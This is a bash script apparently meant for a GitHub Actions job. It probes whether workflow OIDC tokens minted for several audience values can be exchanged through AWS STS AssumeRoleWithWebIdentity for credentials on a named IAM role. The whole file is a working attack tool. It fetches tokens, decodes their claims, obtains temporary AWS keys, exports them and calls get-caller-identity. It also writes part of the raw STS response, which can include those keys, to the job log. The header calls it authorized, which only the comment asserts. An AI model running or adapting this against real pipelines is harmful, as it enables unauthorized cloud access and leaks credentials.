#!/usr/bin/env bash
# OIDC -> STS AssumeRoleWithWebIdentity audience-mutation probe (authorized true_dex / Inc4 dev account)
set -u
ROLE="arn:aws:iam::131475704591:role/my-github-actions-role"
echo "=== OIDC_PROBE_START ==="
if [ -z "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ]; then echo "OIDC_UNAVAILABLE"; exit 0; fi
for AUD in "sts.amazonaws.com" "https://github.com/inc4" "https://token.actions.githubusercontent.com"; do
  echo "--- AUDIENCE: $AUD"
  RESP=$(curl -sS -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=${AUD}")
  TOK=$(printf '%s' "$RESP" | python3 -I -c "import sys,json;print(json.load(sys.stdin).get('value',''))" 2>/dev/null || true)
  if [ -z "$TOK" ]; then echo "TOKEN_EMPTY"; continue; fi
  python3 -I - "$TOK" "$AUD" <<'PY' || true
import sys,base64,json
t=sys.argv[1]; a=sys.argv[2]
p=t.split('.')[1]; p+='='*(-len(p)%4)
try:
    d=json.loads(base64.urlsafe_b64decode(p))
    print('CLAIMS aud=%r sub=%r' % (d.get('aud'), d.get('sub')))
except Exception as e:
    print('JWT_DECODE_ERR', repr(e))
PY
  XML=$(curl -sS "https://sts.amazonaws.com/" \
    --data-urlencode "Action=AssumeRoleWithWebIdentity" \
    --data-urlencode "Version=2011-06-15" \
    --data-urlencode "RoleArn=$ROLE" \
    --data-urlencode "RoleSessionName=probe-$(date +%s)" \
    --data-urlencode "DurationSeconds=3600" \
    --data-urlencode "WebIdentityToken=$TOK")
  printf 'STS_RESULT: %s\n' "$(printf '%s' "$XML" | tr '\n' ' ' | head -c 600)"
  AK=$(printf '%s' "$XML" | python3 -I -c "import sys,re;s=sys.stdin.read();m=re.search(r'<AccessKeyId>([^<]+)</AccessKeyId>',s);print(m.group(1) if m else '')" 2>/dev/null || true)
  if [ -n "$AK" ] && command -v aws >/dev/null 2>&1; then
    export AWS_ACCESS_KEY_ID="$AK"
    export AWS_SECRET_ACCESS_KEY=$(printf '%s' "$XML" | python3 -I -c "import sys,re;s=sys.stdin.read();m=re.search(r'<SecretAccessKey>([^<]+)</SecretAccessKey>',s);print(m.group(1) if m else '')" 2>/dev/null)
    export AWS_SESSION_TOKEN=$(printf '%s' "$XML" | python3 -I -c "import sys,re;s=sys.stdin.read();m=re.search(r'<SessionToken>([^<]+)</SessionToken>',s);print(m.group(1) if m else '')" 2>/dev/null)
    echo "CALLER_IDENTITY:"; aws sts get-caller-identity 2>&1 | head -10 || true
  fi
done
echo "=== OIDC_PROBE_END ==="
exit 0
